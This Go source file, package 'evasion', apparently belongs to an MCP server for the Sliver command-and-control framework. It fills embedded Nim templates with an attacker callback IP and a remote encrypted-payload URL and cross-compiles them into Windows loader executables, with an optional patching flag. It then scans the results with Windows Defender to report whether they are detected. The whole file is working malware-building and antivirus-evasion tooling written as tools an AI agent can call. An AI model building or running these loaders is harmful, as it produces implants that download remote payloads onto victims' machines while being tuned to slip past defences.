package evasion

import (
	"bytes"
	"context"
	"crypto/rand"
	_ "embed"
	"errors"
	"fmt"
	"io"
	"net"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"time"
)

const DefenderPath = `C:\Program Files\Windows Defender\MpCmdRun.exe`

// Command describes one local process invocation without a shell.
type Command struct {
	Name string
	Args []string
	Dir  string
	Env  []string
}

// CommandResult preserves local process output separately from transport errors.
type CommandResult struct {
	ExitCode int
	Stdout   string
	Stderr   string
}

// CommandRunner permits deterministic local compiler and Defender tests.
type CommandRunner interface {
	Run(context.Context, Command) (CommandResult, error)
}

// ExecRunner executes commands on the MCP server host.
type ExecRunner struct{}

func (ExecRunner) Run(ctx context.Context, command Command) (CommandResult, error) {
	process := exec.CommandContext(ctx, command.Name, command.Args...)
	process.Dir = command.Dir
	process.Env = append(os.Environ(), command.Env...)
	var stdout, stderr bytes.Buffer
	process.Stdout = &stdout
	process.Stderr = &stderr
	err := process.Run()
	result := CommandResult{Stdout: stdout.String(), Stderr: stderr.String()}
	if ctx.Err() != nil {
		return result, ctx.Err()
	}
	if err == nil {
		return result, nil
	}
	var exitError *exec.ExitError
	if errors.As(err, &exitError) {
		result.ExitCode = exitError.ExitCode()
		return result, nil
	}
	return result, err
}

// Engine contains the replaceable local dependencies used by MCP handlers.
type Engine struct {
	Random   io.Reader
	Loaders  LoaderBuilder
	Commands CommandRunner
	GOOS     string
}

// DefaultEngine uses real randomness and local processes. No process runs until a tool is called.
func DefaultEngine() *Engine {
	runner := ExecRunner{}
	return &Engine{Random: rand.Reader, Loaders: &Compiler{Runner: runner}, Commands: runner, GOOS: runtime.GOOS}
}

// BuildOptions controls generation and cross-compilation of both loaders.
type BuildOptions struct {
	CallbackIP    string
	PayloadURL    string
	KeysDir       string
	OutputDir     string
	EnablePatches bool
	// WriteFile is supplied by the MCP boundary to use its no-follow artifact writer.
	WriteFile func(path string, data []byte) error
}

// BuildResult contains paths only after both compiler outputs are nonempty.
type BuildResult struct {
	RemoteLoader string
	LocalLoader  string
	RemoteSource string
	LocalSource  string
	PayloadURL   string
	Output       string
}

// LoaderBuilder is the pipeline's typed build-stage dependency.
type LoaderBuilder interface {
	Build(context.Context, BuildOptions) (BuildResult, error)
}

// ErrMissingOutput distinguishes false-success compiler exits from compile failures.
var ErrMissingOutput = errors.New("loader compiler returned success but produced a missing or empty output")

// StageError identifies the exact pipeline operation that failed without parsing output text.
type StageError struct {
	Stage string
	Err   error
}

func (e *StageError) Error() string { return e.Stage + ": " + e.Err.Error() }
func (e *StageError) Unwrap() error { return e.Err }

// Compiler generates real Nim sources and invokes nim with MinGW Windows settings.
type Compiler struct {
	Runner  CommandRunner
	NimPath string
}

//go:embed templates/loader_common.nim.tmpl
var loaderCommonTemplate string

//go:embed templates/loader_remote.nim.tmpl
var loaderRemoteTemplate string

//go:embed templates/loader_local.nim.tmpl
var loaderLocalTemplate string

// ValidateLoaderConnection validates callback and payload inputs before any
// compiler, filesystem, or implant-generation side effect.
func ValidateLoaderConnection(callbackIP, payloadURL string) error {
	if net.ParseIP(callbackIP) == nil {
		return fmt.Errorf("callback_ip must be a valid IPv4 or IPv6 address")
	}
	if payloadURL != "" {
		parsed, err := url.Parse(payloadURL)
		if err != nil || !parsed.IsAbs() || parsed.Scheme != "https" || parsed.Hostname() == "" {
			return fmt.Errorf("payload_url must be a valid absolute HTTPS URL")
		}
	}
	return nil
}

// DefaultPayloadURL keeps the reference path while correcting its inconsistent docstring.
func DefaultPayloadURL(callbackIP string) string {
	return (&url.URL{Scheme: "https", Host: net.JoinHostPort(callbackIP, "443"), Path: "/payload.enc"}).String()
}

func writePrivateBuildFile(options BuildOptions, path string, data []byte) error {
	if options.WriteFile != nil {
		return options.WriteFile(path, data)
	}
	if info, err := os.Lstat(path); err == nil {
		if !info.Mode().IsRegular() {
			return fmt.Errorf("output file must be a regular non-symlink file")
		}
	} else if !os.IsNotExist(err) {
		return fmt.Errorf("inspect output file: %w", err)
	}
	if err := os.WriteFile(path, data, 0o600); err != nil {
		return err
	}
	return os.Chmod(path, 0o600)
}

func removePreviousCompilerOutput(path string) error {
	if _, err := os.Lstat(path); err != nil {
		if os.IsNotExist(err) {
			return nil
		}
		return fmt.Errorf("inspect previous compiler output: %w", err)
	}
	if err := os.Remove(path); err != nil {
		return fmt.Errorf("remove previous compiler output: %w", err)
	}
	return nil
}

func validateCompilerOutput(path string) error {
	info, err := os.Lstat(path)
	if err != nil {
		return fmt.Errorf("%w: %v", ErrMissingOutput, err)
	}
	if !info.Mode().IsRegular() || info.Size() == 0 {
		return fmt.Errorf("%w: output is not a regular nonempty file", ErrMissingOutput)
	}
	return nil
}

func (c *Compiler) Build(ctx context.Context, options BuildOptions) (BuildResult, error) {
	if err := ValidateLoaderConnection(options.CallbackIP, options.PayloadURL); err != nil {
		return BuildResult{}, err
	}
	if options.OutputDir == "" {
		return BuildResult{}, fmt.Errorf("output directory is required")
	}
	if options.KeysDir == "" {
		options.KeysDir = options.OutputDir
	}
	if options.PayloadURL == "" {
		options.PayloadURL = DefaultPayloadURL(options.CallbackIP)
	}
	keysPath := filepath.Join(options.KeysDir, "crypto_keys.nim")
	keyModule, err := os.ReadFile(keysPath)
	if err != nil {
		return BuildResult{}, fmt.Errorf("read crypto_keys.nim: %w", err)
	}
	if len(keyModule) == 0 || !bytes.Contains(keyModule, []byte("proc decryptPayload*")) {
		return BuildResult{}, fmt.Errorf("crypto_keys.nim is empty or lacks decryptPayload")
	}
	if err := os.MkdirAll(options.OutputDir, 0o700); err != nil {
		return BuildResult{}, fmt.Errorf("create loader output directory: %w", err)
	}
	outputInfo, err := os.Lstat(options.OutputDir)
	if err != nil || !outputInfo.IsDir() || outputInfo.Mode()&os.ModeSymlink != 0 {
		return BuildResult{}, fmt.Errorf("loader output directory must be a real directory without symlinks")
	}
	if err := os.Chmod(options.OutputDir, 0o700); err != nil {
		return BuildResult{}, fmt.Errorf("secure loader output directory permissions: %w", err)
	}
	destinationKeys := filepath.Join(options.OutputDir, "crypto_keys.nim")
	// Always rewrite through the private writer, including an in-place key module,
	// so preexisting 0644 permissions are repaired and final symlinks are rejected.
	if err := writePrivateBuildFile(options, destinationKeys, keyModule); err != nil {
		return BuildResult{}, fmt.Errorf("copy crypto_keys.nim: %w", err)
	}

	remoteSource := filepath.Join(options.OutputDir, "loader_remote.nim")
	localSource := filepath.Join(options.OutputDir, "loader_local.nim")
	remoteLoader := filepath.Join(options.OutputDir, "loader_remote.exe")
	localLoader := filepath.Join(options.OutputDir, "loader_local.exe")
	common := loaderCommonTemplate
	remote := strings.ReplaceAll(loaderRemoteTemplate, "__COMMON__", common)
	remote = strings.ReplaceAll(remote, "__CALLBACK_IP__", strconv.Quote(options.CallbackIP))
	remote = strings.ReplaceAll(remote, "__PAYLOAD_URL__", strconv.Quote(options.PayloadURL))
	local := strings.ReplaceAll(loaderLocalTemplate, "__COMMON__", common)
	if err := writePrivateBuildFile(options, remoteSource, []byte(remote)); err != nil {
		return BuildResult{}, fmt.Errorf("write remote Nim loader: %w", err)
	}
	if err := writePrivateBuildFile(options, localSource, []byte(local)); err != nil {
		return BuildResult{}, fmt.Errorf("write local Nim loader: %w", err)
	}

	result := BuildResult{
		RemoteLoader: remoteLoader, LocalLoader: localLoader,
		RemoteSource: remoteSource, LocalSource: localSource, PayloadURL: options.PayloadURL,
	}
	runner := c.Runner
	if runner == nil {
		runner = ExecRunner{}
	}
	nim := c.NimPath
	if nim == "" {
		nim = "nim"
	}
	outputs := make([]string, 0, 2)
	for _, target := range []struct {
		name   string
		source string
		output string
	}{
		{"remote", remoteSource, remoteLoader},
		{"local", localSource, localLoader},
	} {
		args := []string{
			"c", "-d:release", "-d:mingw", "--cpu:amd64", "--os:windows",
			"--gcc.exe:x86_64-w64-mingw32-gcc", "--gcc.linkerexe:x86_64-w64-mingw32-gcc",
			"--nimcache:" + filepath.Join(options.OutputDir, ".nimcache-"+target.name),
			"-o:" + target.output,
		}
		environment := []string{}
		if options.EnablePatches {
			args = append(args, "-d:enablePatches")
			environment = append(environment, "ENABLE_PATCHES=1")
		}
		args = append(args, target.source)
		if err := removePreviousCompilerOutput(target.output); err != nil {
			return BuildResult{}, fmt.Errorf("prepare %s loader output: %w", target.name, err)
		}
		commandResult, runErr := runner.Run(ctx, Command{Name: nim, Args: args, Dir: options.OutputDir, Env: environment})
		if runErr != nil {
			return BuildResult{}, fmt.Errorf("run Nim compiler for %s loader: %w", target.name, runErr)
		}
		combined := strings.TrimSpace(commandResult.Stdout + "\n" + commandResult.Stderr)
		if combined != "" {
			outputs = append(outputs, target.name+": "+combined)
		}
		if commandResult.ExitCode != 0 {
			return BuildResult{}, fmt.Errorf("Nim compiler failed for %s loader (exit %d):\n%s\n%s", target.name, commandResult.ExitCode, commandResult.Stderr, commandResult.Stdout)
		}
		if err := validateCompilerOutput(target.output); err != nil {
			return BuildResult{}, fmt.Errorf("%s loader: %w", target.name, err)
		}
	}
	result.Output = strings.Join(outputs, "\n")
	return result, nil
}

// DefenderResult is returned only for authoritative rc 0 and rc 2 outcomes.
type DefenderResult struct {
	Status   string
	File     string
	Detail   string
	ExitCode int
}

// PreflightDefender scans with the server host's local MpCmdRun.exe.
func PreflightDefender(ctx context.Context, runner CommandRunner, goos, filePath string) (DefenderResult, error) {
	if strings.TrimSpace(filePath) == "" {
		return DefenderResult{}, fmt.Errorf("file_path is required")
	}
	if goos != "windows" {
		return DefenderResult{}, fmt.Errorf("sliver_preflight_defender requires a Windows MCP server host; current OS is %s", goos)
	}
	if runner == nil {
		runner = ExecRunner{}
	}
	scanContext, cancel := context.WithTimeout(ctx, 120*time.Second)
	defer cancel()
	result, err := runner.Run(scanContext, Command{
		Name: DefenderPath,
		Args: []string{"-Scan", "-ScanType", "3", "-File", filePath},
	})
	if err != nil {
		return DefenderResult{}, fmt.Errorf("run local Defender preflight: %w", err)
	}
	detail := strings.TrimSpace(strings.TrimSpace(result.Stdout) + "\n" + strings.TrimSpace(result.Stderr))
	switch result.ExitCode {
	case 0:
		return DefenderResult{Status: "CLEAN", File: filePath, Detail: detail, ExitCode: 0}, nil
	case 2:
		return DefenderResult{Status: "DETECTED", File: filePath, Detail: detail, ExitCode: 2}, nil
	default:
		return DefenderResult{}, fmt.Errorf("Defender scan failed with exit code %d: %s", result.ExitCode, detail)
	}
}
